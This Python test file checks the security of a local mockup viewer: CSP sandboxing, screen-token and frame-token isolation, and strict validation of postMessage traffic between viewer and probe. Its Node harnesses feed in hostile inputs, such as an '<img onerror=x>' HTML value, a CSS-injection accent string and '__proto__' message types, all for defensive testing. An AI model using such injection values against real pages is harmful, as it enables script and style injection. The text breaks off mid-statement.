"""Sandboxed screens: every mockup file carries ``Content-Security-Policy: sandbox allow-scripts allow-forms``,
screens are framed from ``/sf/<screen token>/`` (a prefix that serves mockup files and the probe only), HTML
under it gets the probe script, and the viewer talks to the probe over a checked postMessage protocol.
"""

import json
import re
import shutil
import subprocess
import unittest
from pathlib import Path

from tests.test_frame import CROSS, FrameCase  # noqa: F401  (FrameCase has no tests of its own)
from tests.test_server import TAILNET, page

from artifacts_core import server, shots, store  # noqa: E402

PLUGIN_ROOT = Path(__file__).resolve().parent.parent
WEB = PLUGIN_ROOT / "web"
NODE = shutil.which("node")

SHELL = ('<!doctype html><meta name="t" content="{{TOKEN}}"><meta name="artifacts-base" content="{{BASE}}">'
         '<meta name="artifacts-screens" content="{{SCREENS}}">'
         '<link rel="stylesheet" href="{{BASE}}/static/app.css"><script src="{{BASE}}/static/app.js"></script>')
NAV_DOC = {"Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"}
NAV_FRAME = {"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "iframe"}
SANDBOX = "sandbox allow-scripts allow-forms"


class SandboxCase(FrameCase):
    def setUp(self):
        super().setUp()
        (self.web / "index.html").write_text(SHELL, encoding="utf-8")
        shutil.copy(WEB / "probe.js", self.web / "probe.js")
        (self.folder / "assets" / "logo.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"></svg>')
        self.st = self.app.screen_token
        self.sf = f"/sf/{self.st}"
        self.probe_tag = f'<script src="{self.sf}/static/probe.js"></script>'.encode()

    def template(self):
        tdir = self.tmp / "tpl"
        (tdir / "assets").mkdir(parents=True)
        (tdir / "template.json").write_text(json.dumps({"schema": 1, "project": "acme", "title": "Acme",
                                                        "screens": [{"name": "card", "file": "card.html"}]}))
        (tdir / "card.html").write_text("<!doctype html><html><head><title>Card</title></head><body>c</body></html>")
        (tdir / "assets" / "t.css").write_text("p{}")
        store.register_template("acme", tdir, data=self.data)

    def version(self):
        st, _, _ = self.request("POST", f"/api/artifacts/{self.aid}/versions", {"label": "v1"})
        self.assertEqual(st, 200)

    def file_routes(self):
        """(path without prefix, is HTML) for every kind of mockup file route."""
        self.template()
        self.version()
        return [(f"/a/{self.aid}/f/1-list.html", True), (f"/a/{self.aid}/f/assets/app.css", False),
                (f"/a/{self.aid}/f/assets/data.json", False), (f"/a/{self.aid}/v/1/f/1-list.html", True),
                (f"/a/{self.aid}/v/1/f/assets/app.css", False), ("/t/acme/f/card.html", True),
                ("/t/acme/f/assets/t.css", False)]

    def assert_screen_headers(self, resp, what=""):
        self.assertEqual(resp.getheader("Access-Control-Allow-Origin"), "null", what)
        self.assertEqual(resp.getheader("Referrer-Policy"), "no-referrer", what)
        self.assertEqual(resp.getheader("Cross-Origin-Resource-Policy"), "cross-origin", what)
        self.assertIsNone(resp.getheader("Access-Control-Allow-Credentials"), what)
        csp = resp.getheader("Content-Security-Policy") or ""
        self.assertTrue(csp.startswith(SANDBOX + ";"), (what, csp))
        self.assertNotIn("frame-ancestors", csp, what)


class ScreenTokenTests(SandboxCase):
    def test_screen_token_in_server_json_and_distinct(self):
        info = json.loads((self.data / "server.json").read_text())
        self.assertEqual(info["screen_token"], self.st)
        self.assertEqual(len({self.st, self.token, self.ft}), 3)
        self.assertGreaterEqual(len(self.st), 24)

    def test_new_screen_token_per_start(self):
        old = self.st
        self.app.shutdown()
        self.start_app()
        self.assertNotEqual(self.app.screen_token, old)
        self.assertEqual(self.get(f"/sf/{old}/a/{self.aid}/f/1-list.html")[0], 403)

    def test_cross_site_requests_are_accepted_under_the_prefix(self):
        for path, _html in self.file_routes():
            kinds = ("iframe", "fetch") if _html else ("style", "script", "image", "fetch")
            for kind in kinds:
                st, resp, _ = self.get(self.sf + path, headers=CROSS[kind])
                self.assertEqual(st, 200, (path, kind))
                self.assert_screen_headers(resp, path)
                self.assertNotIn("allow-same-origin", resp.getheader("Content-Security-Policy"))

    def test_wrong_or_missing_screen_token_is_403(self):
        p = f"/a/{self.aid}/f/1-list.html"
        bad = ["/sf", "/sf/", "/sf//a/x/f/1.html", f"/sf/wrong{p}", f"/sf/{self.st}x{p}", f"/sf/{self.st[:-1]}{p}",
               f"/sf/{self.token}{p}", f"/sf/{self.ft}{p}"]
        for path in bad:
            for headers in ({}, CROSS["iframe"]):
                st, resp, body = self.get(path, headers=headers)
                self.assertEqual((st, body["error"]), (403, "bad_screen_token"), path)
                self.assert_no_cors(resp, path)
        # and the screen token is not a frame token
        st, _, body = self.get(f"/ft/{self.st}/api/health", headers=CROSS["fetch"])
        self.assertEqual((st, body["error"]), (403, "bad_frame_token"))

    def test_prefix_never_serves_shell_api_or_viewer_files(self):
        for rest in ("", "/", f"/a/{self.aid}", "/t/acme", "/api/health", "/api/artifacts", f"/api/artifacts/{self.aid}",
                     f"/api/events?id={self.aid}", "/static/app.js", "/static/app.css", "/static/index.html",
                     "/favicon.ico", f"/ft/{self.ft}/a/{self.aid}", f"/ft/{self.ft}/api/health",
                     f"{self.sf}/a/{self.aid}/f/1-list.html", f"/a/{self.aid}/f/", f"/a/{self.aid}/f"):
            for headers in ({}, CROSS["fetch"], CROSS["iframe"]):
                st, resp, body = self.get(self.sf + rest, headers=headers)
                self.assertIn(st, (403, 404), rest)
                raw = body if isinstance(body, bytes) else json.dumps(body).encode()
                self.assertNotIn(self.token.encode(), raw, rest)
                self.assertNotIn(self.ft.encode(), raw, rest)

    def test_prefix_is_read_only(self):
        url = f"{self.sf}/api/artifacts/{self.aid}/comments"
        good = {"screen": "1-list.html", "viewport": "desktop", "x": 0.5, "y": 1, "text": "x"}
        for method in ("POST", "PATCH", "PUT", "DELETE"):
            st, resp, body = self.request(method, url, good, headers=CROSS["fetch"])  # with the write token
            self.assertEqual((st, body["error"]), (405, "method_not_allowed"), method)
        st, _, _ = self.request("OPTIONS", url, token=False, ctype=None,
                                headers={**CROSS["fetch"], "Access-Control-Request-Method": "POST"})
        self.assertEqual(st, 405)
        self.assertEqual(self.get(f"/api/artifacts/{self.aid}")[2]["comments"], [])

    def test_no_token_ever_leaves_under_the_prefix(self):
        for path, _html in self.file_routes():
            for method in ("GET", "HEAD"):
                st, resp, body = self.request(method, self.sf + path, headers=CROSS["iframe"])
                self.assertEqual(st, 200, path)
                raw = (body if isinstance(body, bytes) else json.dumps(body).encode()) + str(resp.getheaders()).encode()
                self.assertNotIn(self.token.encode(), raw, path)
                self.assertNotIn(self.ft.encode(), raw, path)
        st, resp, body = self.get(f"{self.sf}/static/probe.js", headers=CROSS["script"])
        self.assertEqual(st, 200)
        self.assertNotIn(self.token.encode(), body)

    def test_screen_token_is_not_logged(self):
        import io
        import sys
        import time
        from unittest import mock

        self.app.quiet = False
        err = io.StringIO()
        with mock.patch.object(sys, "stderr", err):
            self.get(f"{self.sf}/a/{self.aid}/f/1-list.html", headers=CROSS["iframe"])
            self.get(f"/sf/{self.st}zz/a/x")
            time.sleep(0.1)
        self.app.quiet = True
        self.assertIn("/sf/", err.getvalue())
        self.assertNotIn(self.st, err.getvalue())


class SandboxPolicyTests(SandboxCase):
    def test_plain_file_responses_are_sandboxed(self):
        for path, html_file in self.file_routes():
            st, resp, body = self.get(path)  # no Sec-Fetch-*: curl, served as is
            self.assertEqual(st, 200, path)
            csp = resp.getheader("Content-Security-Policy")
            self.assertIn("frame-ancestors 'self'", csp, path)
            self.assertIn(SANDBOX + ";", csp, path)
            self.assertNotIn("allow-same-origin", csp)
            self.assertIsNone(resp.getheader("Access-Control-Allow-Origin"), path)
            if html_file:
                self.assertNotIn(b"probe.js", body, path)  # only screens under the prefix get the probe

    def test_framed_file_responses_are_sandboxed(self):
        for path, html_file in self.file_routes():
            if html_file:
                continue
            st, resp, _ = self.get(self.pre + path, headers=CROSS["style"])
            self.assertEqual(st, 200, path)
            self.assert_framed_headers(resp, path)
            self.assertTrue(resp.getheader("Content-Security-Policy").startswith(SANDBOX + ";"), path)

    def test_network_stays_on_this_server(self):
        st, resp, _ = self.get(f"{self.sf}/a/{self.aid}/f/1-list.html", headers=CROSS["iframe"])
        csp = resp.getheader("Content-Security-Policy")
        directives = {d.split()[0]: d.split()[1:] for d in (x.strip() for x in csp.split(";")) if d}
        own = f"http://127.0.0.1:{self.port}"
        self.assertEqual(directives["sandbox"], ["allow-scripts", "allow-forms"])
        for name in ("default-src", "style-src", "font-src", "form-action"):
            self.assertIn("'self'", directives[name], name)
            self.assertIn(own, directives[name], name)
            for src in directives[name]:
                self.assertFalse(src in ("*", "http:", "https:") or src.startswith("http://*"), (name, src))
        for name in ("default-src", "style-src"):
            self.assertIn("'unsafe-inline'", directives[name])
        self.assertIn("data:", directives["default-src"])
        self.assertIn("blob:", directives["default-src"])
        self.assertNotIn("https://fonts.googleapis.com", directives["default-src"])  # fonts only for CSS and fonts
        self.assertIn("https://fonts.gstatic.com", directives["font-src"])
        # the Host the browser used is named, an IPv6 literal is not (not a valid CSP host)
        st, resp, _ = self.get(f"{self.sf}/a/{self.aid}/f/1-list.html", host=f"{TAILNET}:{self.port}")
        self.assertIn(f"http://{TAILNET}:{self.port}", resp.getheader("Content-Security-Policy"))
        st, resp, _ = self.get(f"{self.sf}/a/{self.aid}/f/1-list.html", host=f"[::1]:{self.port}")
        self.assertEqual(st, 200)
        self.assertNotIn("[", resp.getheader("Content-Security-Policy"))

    def test_viewer_responses_are_not_sandboxed(self):
        for path in ("/", f"/a/{self.aid}", "/static/app.js", "/api/health"):
            st, resp, _ = self.get(path)
            self.assertEqual(st, 200, path)
            self.assertEqual(resp.getheader("Content-Security-Policy"), self.app.frame_ancestors(), path)

    def test_shell_learns_the_screen_prefix(self):
        for path, headers in ((f"/a/{self.aid}", {}), (f"{self.pre}/a/{self.aid}", CROSS["iframe"])):
            st, _, body = self.get(path, headers=headers)
            self.assertEqual(st, 200)
            self.assertIn(f'name="artifacts-screens" content="{self.sf}"', body.decode(), path)


class RedirectTests(SandboxCase):
    def test_navigation_to_a_screen_goes_under_the_prefix(self):
        self.template()
        self.version()
        for path in (f"/a/{self.aid}/f/1-list.html", f"/a/{self.aid}/f/1-list.html?step=2",
                     f"/a/{self.aid}/v/1/f/1-list.html", "/t/acme/f/card.html", f"/a/{self.aid}/f/assets/logo.svg"):
            for headers in (NAV_DOC, NAV_FRAME, {**NAV_DOC, "Sec-Fetch-Site": "cross-site"}):
                st, resp, body = self.get(path, headers=headers)
                self.assertEqual(st, 302, (path, headers))
                self.assertEqual(resp.getheader("Location"), self.sf + path)
                self.assertNotIn(self.token.encode(), body)
            # and the target is served
            st, resp, body = self.get(self.sf + path, headers=NAV_DOC)
            self.assertEqual(st, 200, path)
        # a cross-site frame is still refused, a stylesheet is not redirected, a missing file stays 404
        st, _, body = self.get(f"/a/{self.aid}/f/1-list.html", headers={**NAV_FRAME, "Sec-Fetch-Site": "cross-site"})
        self.assertEqual((st, body["error"]), (403, "cross_site"))
        self.assertEqual(self.get(f"/a/{self.aid}/f/assets/app.css", headers=NAV_DOC)[0], 200)
        self.assertEqual(self.get(f"/a/{self.aid}/f/nothing.html", headers=NAV_DOC)[0], 404)

    def test_no_screen_runs_under_the_frame_prefix(self):
        # The Design page's covers ask for screens under /ft: a document there would hold the frame token.
        for headers in (CROSS["iframe"], NAV_FRAME, CROSS["fetch"], {}):
            st, resp, body = self.get(f"{self.pre}/a/{self.aid}/f/1-list.html", headers=headers)
            self.assertEqual(st, 302, headers)
            self.assertEqual(resp.getheader("Location"), f"{self.sf}/a/{self.aid}/f/1-list.html")
            self.assertEqual(body, b"")
        st, resp, _ = self.get(f"{self.pre}/a/{self.aid}/f/assets/logo.svg", headers=CROSS["image"])
        self.assertEqual(st, 302)

    def test_any_navigation_under_the_frame_prefix_leaves_it(self):
        # Defence in depth: whatever the extension (a document type added later included), a mockup file opened
        # as a page under /ft goes to /sf, so no document ever has the frame token in its address.
        (self.folder / "assets" / "feed.xml").write_text("<x/>", encoding="utf-8")
        from unittest import mock

        added = mock.patch.dict(server.TEXT_TYPES, {".xml": "application/xml"})  # a document type added later
        added.start()
        self.addCleanup(added.stop)
        self.assertEqual(self.get(f"{self.sf}/a/{self.aid}/f/assets/feed.xml", headers=NAV_FRAME)[0], 200)
        for rel in ("assets/app.css", "assets/data.json", "assets/feed.xml"):
            for headers in (CROSS["iframe"], NAV_FRAME, NAV_DOC):
                st, resp, body = self.get(f"{self.pre}/a/{self.aid}/f/{rel}", headers=headers)
                self.assertEqual(st, 302, (rel, headers))
                self.assertEqual(resp.getheader("Location"), f"{self.sf}/a/{self.aid}/f/{rel}")
                self.assertEqual(body, b"")
        # as a subresource (stylesheet, fetch) it is still served under /ft, and outside /ft nothing changes
        self.assertEqual(self.get(f"{self.pre}/a/{self.aid}/f/assets/app.css", headers=CROSS["style"])[:3:2],
                         (200, b"body{}"))
        self.assertEqual(self.get(f"{self.pre}/a/{self.aid}/f/assets/data.json", headers=CROSS["fetch"])[0], 200)
        self.assertEqual(self.get(f"/a/{self.aid}/f/assets/app.css", headers=NAV_DOC)[0], 200)


class ProbeInjectionTests(SandboxCase):
    def test_html_under_the_prefix_gets_the_probe(self):
        path = f"{self.sf}/a/{self.aid}/f/1-list.html"
        st, resp, body = self.get(path, headers=CROSS["iframe"])
        self.assertEqual(st, 200)
        self.assertTrue(body.startswith(b"<!doctype html><html><head>" + self.probe_tag), body[:120])
        self.assertEqual(int(resp.getheader("Content-Length")), len(body))
        raw = (self.folder / "1-list.html").read_bytes()
        self.assertEqual(body.replace(self.probe_tag, b"", 1), raw)
        st, resp, head_body = self.request("HEAD", path, headers=CROSS["iframe"])
        self.assertEqual((st, head_body), (200, b""))
        self.assertEqual(int(resp.getheader("Content-Length")), len(body))

    def test_only_html_and_only_under_the_prefix(self):
        st, _, body = self.get(f"{self.sf}/a/{self.aid}/f/assets/app.css", headers=CROSS["style"])
        self.assertEqual((st, body), (200, b"body{}"))
        st, _, body = self.get(f"{self.sf}/a/{self.aid}/f/assets/logo.svg", headers=CROSS["image"])
        self.assertNotIn(b"probe", body)
        self.assertNotIn(b"probe", self.get(f"/a/{self.aid}/f/1-list.html")[2])

    def test_probe_script_is_served_under_the_prefix_only(self):
        st, resp, body = self.get(f"{self.sf}/static/probe.js", headers=CROSS["script"])
        self.assertEqual(st, 200)
        self.assertEqual(resp.getheader("Content-Type"), "text/javascript; charset=utf-8")
        self.assertEqual(body, (WEB / "probe.js").read_bytes())
        self.assert_screen_headers(resp)

    def test_inject_probe_placement(self):
        tag = b'<script src="/sf/T/static/probe.js"></script>'
        cases = {
            b"<!DOCTYPE html><html lang=en><HEAD data-x='1'><title>x</title>": b"<!DOCTYPE html><html lang=en><HEAD data-x='1'>" + tag,
            b"<!doctype html><html><header>h</header>": b"<!doctype html><html>" + tag + b"<header>",
            b"<!doctype html>\n<p>no html tag": b"<!doctype html>" + tag + b"\n<p>",
            b"<!-- c --><!doctype html><p>x": b"<!-- c --><!doctype html>" + tag,
            b"<p>bare": tag + b"<p>bare",
            b"\xef\xbb\xbf<p>bom": b"\xef\xbb\xbf" + tag + b"<p>",
        }
        for src, start in cases.items():
            out = server.inject_probe(src, "/sf/T/static/probe.js")
            self.assertTrue(out.startswith(start), (src, out))
            self.assertEqual(out.replace(tag, b"", 1), src)
        utf16 = "﻿<html><head>".encode("utf-16")
        self.assertEqual(server.inject_probe(utf16, "/x"), utf16)
        # the doctype stays first (anything before it switches the page to quirks mode)
        out = server.inject_probe(page("t", "x").encode(), "/sf/T/static/probe.js")
        self.assertTrue(out.lower().startswith(b"<!doctype html>"))


class ShippedWebTests(unittest.TestCase):
    """The shipped viewer files: every screen frame is sandboxed and nothing reaches into a screen's DOM."""

    def read(self, name):
        return (WEB / name).read_text(encoding="utf-8")

    def test_index_declares_the_screen_prefix_and_loads_frames_first(self):
        html = self.read("index.html")
        self.assertIn('<meta name="artifacts-screens" content="{{SCREENS}}">', html)
        self.assertLess(html.index("/static/util.js"), html.index("/static/frames.js"))
        for later in ("gallery.js", "canvas.js", "focus.js"):
            self.assertLess(html.index("/static/frames.js"), html.index("/static/" + later), later)
        self.assertNotIn("probe.js", html)  # the probe is for screens, never the viewer

    def test_no_viewer_code_reaches_into_a_screen(self):
        for f in sorted(WEB.glob("*.js")):
            text = f.read_text(encoding="utf-8")
            self.assertNotIn("contentDocument", text, f.name)
            self.assertNotIn(".contentWindow.document", text, f.name)
            self.assertNotIn("contentWindow.location.href", text, f.name)
            if f.name != "frames.js":
                self.assertIsNone(re.search(r"""h\(\s*['"]iframe""", text), f"{f.name} makes an iframe without AV.Frames")
        frames = self.read("frames.js")
        self.assertIn("const SANDBOX = 'allow-scripts allow-forms';", frames)
        for f in sorted(WEB.glob("*.js")):  # in a string literal, that is (the comments name it)
            self.assertIsNone(re.search(r"""["'`][^"'`\n]*allow-same-origin""", f.read_text(encoding="utf-8")), f.name)
        self.assertIn("f.contentWindow === e.source", frames)
        self.assertIn("d.ns !== NS || d.v !== V", frames)

    def test_probe_rules(self):
        probe = self.read("probe.js")
        self.assertNotIn("</script", probe.lower())  # it is also fine inlined
        self.assertIn("e.source !== parent", probe)
        self.assertIn("parent.postMessage(msg, '*')", probe)
        self.assertNotRegex(probe, r"innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function")
        self.assertIn("NS = 'artifacts-probe'", probe)
        self.assertIn("V = 1", probe)


@unittest.skipUnless(NODE, "node is not installed")
class SyntaxTests(unittest.TestCase):
    def test_node_check(self):
        files = sorted(WEB.glob("*.js")) + sorted((PLUGIN_ROOT / "dashboard" / "dist").glob("*.js"))
        for f in files:
            res = subprocess.run([NODE, "--check", str(f)], capture_output=True, text=True, timeout=30)
            self.assertEqual(res.returncode, 0, f"{f.name}: {res.stderr}")
        plugin = (PLUGIN_ROOT / "desktop" / "plugin.js").read_text(encoding="utf-8")
        res = subprocess.run([NODE, "--input-type=module", "--check"], input=plugin, capture_output=True,
                             text=True, timeout=30)
        self.assertEqual(res.returncode, 0, res.stderr)


FRAMES_SCRIPT = r"""
const vm = require('vm');
const fs = require('fs');
const listeners = {};
const iframes = [];
const ctx = {
  console, setTimeout, clearTimeout,
  getComputedStyle: () => ({ getPropertyValue: () => ' #123456 ' }),
  document: { documentElement: {}, querySelectorAll: (sel) => (sel === 'iframe' ? iframes : []) },
  addEventListener: (type, fn) => { listeners[type] = fn; },
};
ctx.window = ctx;
ctx.AV = { h: (tag, attrs) => {
  const el = { tag, a: Object.assign({}, attrs), setAttribute(k, v) { this.a[k] = v; }, getAttribute(k) { return this.a[k]; } };
  return el;
} };
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(process.argv[1], 'utf8'), ctx);
const F = ctx.AV.Frames;
const win = (name) => ({ name, posted: [], postMessage(m, o) { this.posted.push([m, o]); } });
const got = [];
const fr = F.create({ class: 'x', sandbox: 'allow-same-origin allow-scripts' }, (msg) => got.push(msg));
fr.contentWindow = win('screen');
iframes.push(fr);
const stray = { contentWindow: win('stray') };  // an iframe the viewer did not make with Frames.create
iframes.push(stray);
const send = (source, data, origin) => listeners.message({ source, data, origin: origin === undefined ? 'null' : origin });
const M = (type, o) => Object.assign({ ns: 'artifacts-probe', v: 1, type }, o || {});
const out = { attrs: fr.a };
F.config(fr, { highlight: true });
out.postedBeforeReady = fr.contentWindow.posted.length;
send(fr.contentWindow, M('ready', { href: 'http://h/sf/T/a/x/f/1.html' }));
out.configOnReady = fr.contentWindow.posted.map(([m, o]) => [m.ns, m.v, m.type, m.highlight, m.accent, o]);
send(stray.contentWindow, M('ready', { href: 'x' }));
send(win('other'), M('ready', { href: 'x' }));
send(fr.contentWindow, Object.assign(M('ready', { href: 'x' }), { v: 2 }));
send(fr.contentWindow, Object.assign(M('ready', { href: 'x' }), { ns: 'other' }));
send(null, M('ready', { href: 'x' }));
const bad = [
  M('ready', { href: 'x'.repeat(5000) }),
  M('scroll', { x: '1', y: 0, w: 0, h: 0, vw: 0, vh: 0, offsets: [] }),
  M('scroll', { x: 0, y: 0, w: -1, h: 0, vw: 0, vh: 0, offsets: [] }),
  M('scroll', { x: 0, y: 0, w: 0, h: 0, vw: 0, vh: 0, offsets: new Array(501).fill({ off: 0 }) }),
  M('scroll', { x: 0, y: 0, w: 0, h: 0, vw: 0, vh: 0, offsets: [{ off: Infinity }] }),
  M('nexts', { items: new Array(51).fill({ to: 'a', x: 0, y: 0, w: 1, h: 1 }) }),
  M('nexts', { items: [{ to: 5, x: 0, y: 0, w: 1, h: 1 }] }),
  M('link', { href: 'http://x', next: 'yes' }),
  M('link', { href: 'x'.repeat(4097), next: false }),
  M('key', { key: 'a' }),
  M('wheel', { dx: 1e9, dy: 0, mode: 0, x: 0, y: 0 }),
  M('saved', { x: 0, y: 0, panes: [{ path: [-1], left: 0, top: 0 }] }),
  M('eval', {}),
  M('__proto__', {}),
  M('config', { highlight: true }),
];
for (const b of bad) send(fr.contentWindow, b);
out.countAfterBad = got.length;
send(fr.contentWindow, M('link', { href: 'http://h/sf/T/a/x/f/2.html', next: true, html: '<img onerror=x>' }));
send(fr.contentWindow, M('scroll', { x: 0, y: 12, w: 10, h: 20, vw: 10, vh: 5, offsets: [{ off: 3 }, { off: 4, top: 1, bottom: 9 }] }));
send(fr.contentWindow, M('nexts', { items: [{ to: '2.html', x: 1, y: 2, w: 3, h: 4, extra: 1 }] }));
send(fr.contentWindow, M('key', { key: 'Escape' }));
out.got = got;
const p1 = F.inspect(fr, 10, 20);
const sent = fr.contentWindow.posted[fr.contentWindow.posted.length - 1][0];
out.inspectSent = [sent.type, sent.x, sent.y, typeof sent.id];
send(stray.contentWindow, M('inspected', { id: sent.id, pane: true, scrollY: 0, inner: 0, target: null }));
send(fr.contentWindow, M('inspected', { id: sent.id, pane: true, scrollY: 5, inner: 7,
  target: { selector: 'main > button', tag: 'button', text: 'Go', html: '<b>' } }));
const p2 = F.inspect(fr, 1, 1);
const sent2 = fr.contentWindow.posted[fr.contentWindow.posted.length - 1][0];
send(fr.contentWindow, M('inspected', { id: sent2.id, pane: false, scrollY: 0, inner: 0, target: { selector: 'x', tag: '<script>' } }));
// From the right window but not an opaque origin: not one of our sandboxed screens.
const nGot = got.length;
send(fr.contentWindow, M('key', { key: 'Escape' }), 'http://127.0.0.1:9');
out.nonOpaque = got.length - nGot;
// No message that would carry the screen or the frame token is ever posted (targetOrigin is '*').
ctx.AV.screenBase = '/sf/SCREENTOKEN';
ctx.AV.base = '/ft/FRAMETOKEN';
const n0 = fr.contentWindow.posted.length;
F.config(fr, { known: ['/sf/SCREENTOKEN/a/x/f/1.html'] });
F.pins(fr, [{ x: 1, y: 2, note: '/ft/FRAMETOKEN/a' }]);
F.config(fr, { known: ['/a/x/f/1.html'] });
F.pins(fr, [{ x: 1, y: 2 }]);
out.guarded = fr.contentWindow.posted.slice(n0).map(([m]) => [m.type, m.known || null]);
ctx.AV.screenBase = '';
ctx.AV.base = '';
// A frame without a probe is reloaded from the URL it shows now, else from its src attribute.
const fr2 = F.create({}, null);
fr2.contentWindow = win('s2');
fr2.setAttribute('src', '/sf/T/a/x/f/1.html');
F.reload(fr2, '/sf/T/a/x/f/2.svg');
out.reloadSrc = [fr2.getAttribute('src')];
F.reload(fr2);
out.reloadSrc.push(fr2.getAttribute('src'));
Promise.all([p1, p2, F.inspect({}, 0, 0)]).then(([a, b, c]) => {
  out.inspected = [a, b, c];
  console.log(JSON.stringify(out));
});
"""


@unittest.skipUnless(NODE, "node is not installed")
class FramesProtocolTests(unittest.TestCase):
    """web/frames.js (the viewer side) in a stubbed browser: who it listens to and what shapes it accepts."""

    @classmethod
    def setUpClass(cls):
        res = subprocess.run([NODE, "-e", FRAMES_SCRIPT, str(WEB / "frames.js")], capture_output=True, text=True,
                             timeout=30)
        assert res.returncode == 0, res.stderr
        cls.out = json.loads(res.stdout)

    def test_frames_are_sandboxed_without_same_origin(self):
        self.assertEqual(self.out["attrs"]["sandbox"], "allow-scripts allow-forms")  # a caller cannot widen it
        self.assertEqual(self.out["attrs"]["referrerpolicy"], "no-referrer")

    def test_config_waits_for_the_probe_and_goes_to_star(self):
        self.assertEqual(self.out["postedBeforeReady"], 0)
        self.assertEqual(self.out["configOnReady"], [["artifacts-probe", 1, "config", True, "#123456", "*"]])

    def test_only_its_own_frames_and_only_valid_shapes(self):
        got = self.out["got"]
        types = [m["type"] for m in got]
        # one ready (the others came from other windows or with the wrong ns/v), nothing bad got through
        self.assertEqual(types, ["ready", "link", "scroll", "nexts", "key"])
        self.assertEqual(self.out["countAfterBad"], 1)
        self.assertEqual(got[1], {"type": "link", "href": "http://h/sf/T/a/x/f/2.html", "next": True})  # html dropped
        self.assertEqual(got[2]["offsets"], [{"off": 3}, {"off": 4, "clip": {"top": 1, "bottom": 9}}])
        self.assertEqual(got[3]["items"], [{"to": "2.html", "x": 1, "y": 2, "w": 3, "h": 4}])

    def test_inspect_answers_only_from_the_asked_frame(self):
        a, b, c = self.out["inspected"]
        self.assertEqual(self.out["inspectSent"], ["inspect", 10, 20, "number"])
        self.assertEqual(a["target"], {"selector": "main > button", "tag": "button", "text": "Go"})
        self.assertEqual((a["pane"], a["scrollY"], a["inner"]), (True, 5, 7))
        self.assertIsNone(b)  # a bad target tag: the answer is dropped, the ask times out
        self.assertIsNone(c)  # a frame without a probe

    def test_only_opaque_origins(self):
        self.assertEqual(self.out["nonOpaque"], 0)

    def test_no_message_carries_a_token(self):
        # the config and the pins that held a token were not sent at all; the clean ones were
        self.assertEqual(self.out["guarded"], [["config", ["/a/x/f/1.html"]], ["pins", None]])

    def test_reload_without_a_probe_uses_the_shown_screen(self):
        self.assertEqual(self.out["reloadSrc"], ["/sf/T/a/x/f/2.svg", "/sf/T/a/x/f/2.svg"])


PROBE_SCRIPT = r"""
const vm = require('vm');
const fs = require('fs');
function run(top) {
  const posted = [];
  const winL = {};
  const docL = {};
  let reloads = 0;
  const parent = { postMessage(m, o) { posted.push([JSON.parse(JSON.stringify(m)), o]); } };
  const classes = new Set();
  const props = {};
  const de = { classList: { toggle(c, on) { if (on) classes.add(c); else classes.delete(c); } },
    style: { setProperty(k, v) { props[k] = v; } }, appendChild() {}, scrollWidth: 1000, scrollHeight: 3000, children: [] };
  const doc = {
    readyState: 'complete', documentElement: de, head: { appendChild() {} }, body: { scrollWidth: 1000, scrollHeight: 3000 },
    getElementById: () => null, createElement: (t) => ({ tag: t }), addEventListener: (t, fn) => { docL[t] = fn; },
    querySelectorAll: () => [], elementFromPoint: () => null,
  };
  const ctx = {
    console, setTimeout, clearTimeout, URL, document: doc,
    location: { href: 'http://127.0.0.1:1/sf/T/a/x/f/1.html', origin: 'http://127.0.0.1:1', pathname: '/sf/T/a/x/f/1.html',
      reload() { reloads++; } },
    scrollX: 0, scrollY: 40, innerWidth: 1440, innerHeight: 900,
    requestAnimationFrame: (fn) => setTimeout(fn, 0), getComputedStyle: () => ({ overflowY: 'visible' }),
    scrollTo() {}, scrollBy() {}, addEventListener: (t, fn) => { winL[t] = fn; },
  };
  ctx.window = ctx;
  ctx.parent = top ? ctx : parent;
  vm.createContext(ctx);
  vm.runInContext(fs.readFileSync(process.argv[1], 'utf8'), ctx);
  const M = (type, o) => Object.assign({ ns: 'artifacts-probe', v: 1, type }, o || {});
  const cmd = (source, data) => winL.message && winL.message({ source, data });
  const out = { listeners: Object.keys(winL).length + Object.keys(docL).length };
  if (top) return Promise.resolve(Object.assign(out, { posted }));
  out.initial = posted.map(([m, o]) => [m.ns, m.v, m.type, m.href, o]);
  posted.length = 0;
  cmd({}, M('config', { highlight: true }));                       // not the parent
  cmd(parent, Object.assign(M('config', { highlight: true }), { v: 2 }));
  out.classesAfterForeign = Array.from(classes);
  cmd(parent, M('config', { highlight: true, steps: 'yes', inv: 'x', accent: 'red;} body{display:none', known: 'x' }));
  out.afterConfig = [Array.from(classes).sort(), props['--artifact-inv'], props['--artifact-accent'] || null];
  cmd(parent, M('config', { highlight: false, steps: true, inv: 2, accent: '#abc' }));
  out.afterConfig2 = [Array.from(classes).sort(), props['--artifact-inv'], props['--artifact-accent']];
  cmd(parent, M('inspect', { id: 'x', x: 1, y: 1 }));
  cmd(parent, M('inspect', { id: 7, x: 1, y: 2 }));
  cmd(parent, M('constructor', {}));
  cmd(parent, M('__proto__', {}));
  cmd(parent, M('hasOwnProperty', {}));
  cmd(parent, M('reload', {}));
  out.reloads = reloads;
  // `known` holds viewer paths: the probe takes its own "/sf/<token>" prefix off before it compares and posts.
  const click = (next) => docL.click({ defaultPrevented: false, button: 0, preventDefault() {}, stopPropagation() {},
    target: { closest: (sel) => (sel === '[data-next]' ? { getAttribute: () => next } : null) } });
  const nPosted = posted.length;
  cmd(parent, M('config', { next: true, known: ['/a/x/f/2.html'] }));
  click('2.html');                                  // a screen of the flow: handed back, without the prefix
  click('http://127.0.0.1:1/a/x/f/2.html');         // the same path outside the prefix: not a screen
  cmd(parent, M('config', { next: true, known: ['/sf/T/a/x/f/2.html'] }));
  click('2.html');                                  // an old, prefixed list matches nothing
  out.links = posted.slice(nPosted).filter(([m]) => m.type === 'link').map(([m]) => m.href);
  return new Promise((r) => setTimeout(r, 20)).then(() => {
    out.posted = posted.map(([m, o]) => [m.type, o, m.id === undefined ? null : m.id]);
    out.inspected = (posted.find(([m]) => m.type === 'inspected') || [null])[0];
    return out;
  });
}
Promise.all([run(false), run(true)]).then((r) => console.log(JSON.stringify(r)));
"""


@unittest.skipUnless(NODE, "node is not installed")
class ProbeProtocolTests(unittest.TestCase):
    """web/probe.js in a stubbed screen: it talks only to its parent and checks every command."""

    @classmethod
    def setUpClass(cls):
        res = subprocess.run([NODE, "-e", PROBE_SCRIPT, str(WEB / "probe.js")], capture_output=True, text=True,
